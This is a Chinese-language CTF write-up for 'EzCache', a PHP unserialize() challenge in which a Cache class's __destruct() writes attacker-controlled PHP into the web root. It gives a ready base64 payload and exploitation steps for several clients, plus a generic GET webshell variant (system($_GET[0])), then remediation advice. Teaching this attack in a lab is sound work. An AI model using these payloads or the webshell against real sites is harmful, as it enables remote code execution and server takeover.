# EzCache · WriteUp

> 难度：简单 · 类型：Web / PHP 代码审计 · 考点：`unserialize()` 反序列化 + 魔术方法
> 目标：`http://<题目地址>` · 每队独立容器 · flag 在容器内 `/flag`

## 0. 一句话结论

`index.php` 把用户输入直接交给了 `unserialize()`，而项目里唯一的类 `Cache`
在 `__destruct()` 里用两个 **public** 属性拼出文件路径并写入。缓存目录又正好在
Apache 的文档根下，所以一个序列化对象 = 任意 PHP 文件写入 = 读 `/flag`。

## 1. 信息收集

打开题目，页面顶部直接把 `index.php` 的全部源码打出来了：

```
index.php
---------
<?php
define('CACHE_DIR', '/var/www/html/cache/');
require __DIR__ . '/lib/Cache.php';          // <- 关键：被 require 的那个文件
$cache = unserialize(base64_decode($_GET['data']));
...
```

往下一行是输入框（`?data=`），再下面两行事实：缓存目录
`/var/www/html/cache/`、flag 在 `/flag`。

源码里没给的 `lib/Cache.php` 不用猜：同路径直接访问就会原样返回源码
（Apache 对这个文件关掉了 PHP 解析，强制 `text/plain`）：

```bash
curl http://<题目地址>/lib/Cache.php
```

## 2. 源码审计

### 2.1 入口

```php
define('CACHE_DIR', getenv('CACHE_DIR') ?: '/var/www/html/cache/');
require __DIR__ . '/lib/Cache.php';

if (isset($_GET['data'])) {
    $raw = base64_decode((string)$_GET['data'], true);

    if ($raw === false || strlen($raw) > 2048) {
        $msg = 'invalid base64';
    } else {
        $cache = @unserialize($raw);
        $msg = $cache instanceof Cache ? 'cache warmed' : 'not a Cache object';
    }
}
```

三个要点：

1. 输入 `$_GET['data']` 先 base64 decode，再 `unserialize()`；
2. **没有 `allowed_classes` 限制**，任何已定义类都能被实例化；
3. 代码从不调用对象的方法，但对象销毁时 `__destruct()` 会自动执行。

### 2.2 gadget

```php
class Cache
{
    /** @var string entry name, without extension */
    public $key = 'default';

    /** @var string bytes to store */
    public $value = '';

    public function __destruct()
    {
        $path = CACHE_DIR . $this->key . '.php';
        @file_put_contents($path, $this->value);
    }
}
```

审计结论：

| 观察 | 含义 |
| --- | --- |
| `$key` / `$value` 都是 `public` | 序列化时可以直接赋值，完全可控 |
| `__destruct()` 在请求结束时执行 | 不需要调用任何方法，一次请求就触发 |
| 路径 = `CACHE_DIR . $key . '.php'` | 文件名可控，后缀被强制为 `.php` |
| `CACHE_DIR = /var/www/html/cache/` | **在 Apache 文档根目录内**，写进去的 php 可以直接访问 |
| 没有任何过滤 / 校验 | 不限制内容，`<?php` 随便写 |

## 3. 构造 payload

需要实例化 `Cache`，把 `key` 设成 `shell`、`value` 设成一段 PHP 代码。

PHP 序列化格式（`O:<类名长度>:"<类名>":<属性个数>:{ <键><值>... }`）：

| 属性 | 值 | 字节数 |
| --- | --- | --- |
| `key` | `shell` | 5 |
| `value` | `<?php echo file_get_contents('/flag');` | 38 |

```php
O:5:"Cache":2:{s:3:"key";s:5:"shell";s:5:"value";s:38:"<?php echo file_get_contents('/flag');";}
```

> ⚠️ `s:<长度>` 里的长度按**字节**算（不是字符数）。手工改内容时这里最容易翻车：
> 长度不对，`unserialize()` 会直接返回 `false`，页面提示 `not a Cache object`。

base64 之后（128 字符）：

```
Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9
```

## 4. 取 flag 的方式（curl 不是必须的）

两跳永远是同一个逻辑：**先让 `?data=` 反序列化一次**，再 **访问 `/cache/shell.php`**。
下面几种客户端任选一种，效果完全一样。

先记住这两段：

```
BASE    = http://<题目地址>
PAYLOAD = Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9
```

### 4.1 浏览器地址栏（零工具，最省事）

第一跳直接把整条 URL 贴进地址栏：

```
http://<题目地址>/?data=Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9
```

页面显示 `cache warmed` 之后，地址栏改成：

```
http://<题目地址>/cache/shell.php
```

flag 就出现在页面上。

> 这段 payload 里只有 `/`，浏览器不会改写它，所以能直接贴。如果自己生成的 base64
> 里出现 `+`，它在查询串里会被当成空格——把它换成 `%2B`，或者先做一次 urlencode。

### 4.2 页面上的输入框

首页那个 `base64(serialize($cache))` 输入框就是干这个的：把 PAYLOAD 粘进去点
`warm`，浏览器会自动做百分号编码。然后同样访问 `/cache/shell.php`。

### 4.3 curl（保留）

```bash
curl -s "$BASE/?data=$PAYLOAD"        # -> cache warmed
curl -s "$BASE/cache/shell.php"       # -> flag{...}
```

更稳妥的写法是让 curl 自己编码，避免 `+` `/` `=` 被误解：

```bash
curl -s -G --data-urlencode "data=$PAYLOAD" "$BASE/"
# 等价：curl --get --data-urlencode ...
```

### 4.4 Python（标准库，无第三方依赖）

```bash
python3 exploit/solve.py --url "$BASE"
# 或一行：
python3 -c "import base64,urllib.request as u;p='Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9';print(u.urlopen('$BASE/?data='+p).read().decode()[-20:]);print(u.urlopen('$BASE/cache/shell.php').read().decode())"
```

### 4.5 PowerShell（Windows 自带，不需要 curl）

```powershell
powershell -ExecutionPolicy Bypass -File exploit\solve.ps1 -Url "$BASE"
# 会打印 payload、base64、cache warmed，最后输出：
# [+] flag: flag{...}
```

脚本里用的是 `Invoke-WebRequest` + `[Uri]::EscapeDataString()`，不依赖 WSL/Git Bash/curl。

### 4.6 任意 HTTP 客户端 / Burp Repeater

Raw 请求两条即可：

```http
GET /?data=Tzo1OiJDYWNoZSI6Mjp7czozOiJrZXkiO3M6NToic2hlbGwiO3M6NToidmFsdWUiO3M6Mzg6Ijw/cGhwIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJy9mbGFnJyk7Ijt9 HTTP/1.1
Host: <题目地址>
Connection: close

```

```http
GET /cache/shell.php HTTP/1.1
Host: <题目地址>
Connection: close

```

Postman / Yaak / HTTPie 同理：

```bash
http GET "$BASE/?data=$PAYLOAD"          # HTTPie
http GET "$BASE/cache/shell.php"
```

### 4.7 想打命令执行版

把 `value` 换成：

```php
<?php system('cat /flag');
```

对应长度 26，序列化后同样丢进 `?data=`，然后访问 `/cache/shell.php`。
写成 `<?php system($_GET[0]);` 就变成一个标准的 GET 马，`/cache/shell.php?0=id`。

## 5. flag 从哪来

容器启动时 `docker-entrypoint.sh` 会把平台下发的动态 flag 写进容器：

```sh
printf '%s\n' "$GZCTF_FLAG" > /flag
chmod 0444 /flag
```

`0444` 是全局可读，Web 进程（`www-data`）直接能读，不需要提权。
每个队伍拿到的 `GZCTF_FLAG` 不同，所以写出来的 `shell.php` 读到的 flag 也不同。

## 6. 为什么这么设计算"简单题"

完整的攻击面只有两个观察点：

1. **危险函数**：`unserialize()` 处理用户输入且不限类；
2. **魔术方法**：`__destruct()` 把两个可控属性拼成写入路径。

没有 POP 链、没有属性污染绕过、没有任何过滤规则要绕——只要读懂 20 行代码。
真正的新手坑只有两个：序列化的字节长度，以及"php 文件必须写到能访问的目录"。

## 7. 修复建议

```php
// 1) 根本方案：不要反序列化用户输入
$cache = json_decode($raw, true, 512, JSON_THROW_ON_ERROR);

// 2) 必须用时，限制类 + 校验落地路径 + 拒绝 php 内容
$cache = unserialize($raw, ['allowed_classes' => [Cache::class]]);
$name  = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$cache->key);
$path  = realpath(CACHE_DIR) . '/' . $name . '.cache';
if (preg_match('/<\?/i', (string)$cache->value)) {
    return;                     // 拒绝，而不是"过滤后继续写"
}
file_put_contents($path, $cache->value, LOCK_EX);
```

```php
// 3) 架构层面：缓存目录移出文档根，或改存数据库/对象存储
define('CACHE_DIR', '/var/cache/ezcache/');
```

## 8. 踩坑记录

| 现象 | 原因 |
| --- | --- |
| 页面提示 `not a Cache object` | 序列化字符串长度写错（按字符而非字节），或类名/属性名拼错 |
| `?data=` 提示 `invalid base64` | payload 里有 `+` `/` `=`，URL 里没做 urlencode |
| 写入成功但 `/cache/shell.php` 404 | `key` 里带了 `/` 或 `..`，实际落到了别的路径；直接看 `key` 是否只有文件名 |
| 访问 php 返回源码 | 扩展名不是 `.php`（后缀被代码强制拼成 `.php`，一般不会遇到） |
| 短标签 `<?=` 不执行 | 镜像里 `short_open_tag=Off`，用完整 `<?php` |

---

出题人信息：镜像 `ghcr.io/dez-eng/ezcache:v2`（`php:8.1-apache`），端口 80，
flag 由 GZCTF 动态生成并通过 `GZCTF_FLAG` 注入。